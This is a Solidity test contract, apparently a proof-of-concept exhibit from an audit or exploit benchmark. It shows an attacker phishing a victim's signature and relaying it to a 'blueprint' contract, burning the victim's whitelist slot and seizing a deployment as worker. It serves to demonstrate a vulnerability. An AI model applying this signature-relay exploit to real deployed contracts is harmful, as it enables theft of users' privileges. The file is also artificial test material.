// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";
import "../MockERC721.sol";

contract Exploit_9008_L06_r2 is ExhibitHarness {
    function exploit() internal override {
        _impact("token_decimals", 18);
        _impact("cond_victim_signature", 1);
        _impact("cond_victim_mistake", 1);

        MockERC721 nft = new MockERC721();
        blueprint.setNFTContractAddress(address(nft));

        address victim = vm.addr(0xB0B);
        address attacker = vm.addr(0xA11CE);
        _victim(victim);
        _attacker(attacker);
        _protocol(address(blueprint));

        nft.mint(victim, 1);
        blueprint.addWhitelistAddress(victim);

        // Attacker pre-creates a projectId they control
        vm.prank(attacker);
        blueprint.createProjectID();

        // Victim is phished into signing a deployment digest for the attacker's
        // chosen projectId with the attacker as the private worker.
        bytes32 phishProjectId = keccak256("attacker_project");
        string memory prop = "proposal";
        string memory url = "url";
        bytes32 digest = blueprint.getRequestDeploymentDigest(phishProjectId, prop, url);
        (uint8 v, bytes32 r, bytes32 s) = vm.sign(0xB0B, digest);
        bytes memory sig = abi.encodePacked(r, s, v);

        // Attacker relays the victim's signature: whitelist slot of the victim
        // is consumed and the deployment is assigned to the attacker as worker.
        vm.prank(attacker);
        bytes32 requestID = blueprint.createAgentWithWhitelistUsersWithSig(
            phishProjectId, prop, attacker, url, 1, sig
        );

        // Victim's one-time whitelist privilege is burned without their consent
        assertTrue(blueprint.isWhitelistUser(victim), "victim not whitelisted");
        assertEq(uint256(blueprint.whitelistUsers(victim)), 2, "victim slot not burned"); // Pickup

        // Attacker worker completes the deployment: submits proof of deployment
        vm.prank(attacker);
        blueprint.submitProofOfDeployment(phishProjectId, requestID, "attacker_proof");
        assertEq(
            keccak256(bytes(blueprint.getDeploymentProof(requestID))),
            keccak256(bytes("attacker_proof")),
            "attacker did not gain usable deployment"
        );
    }
}

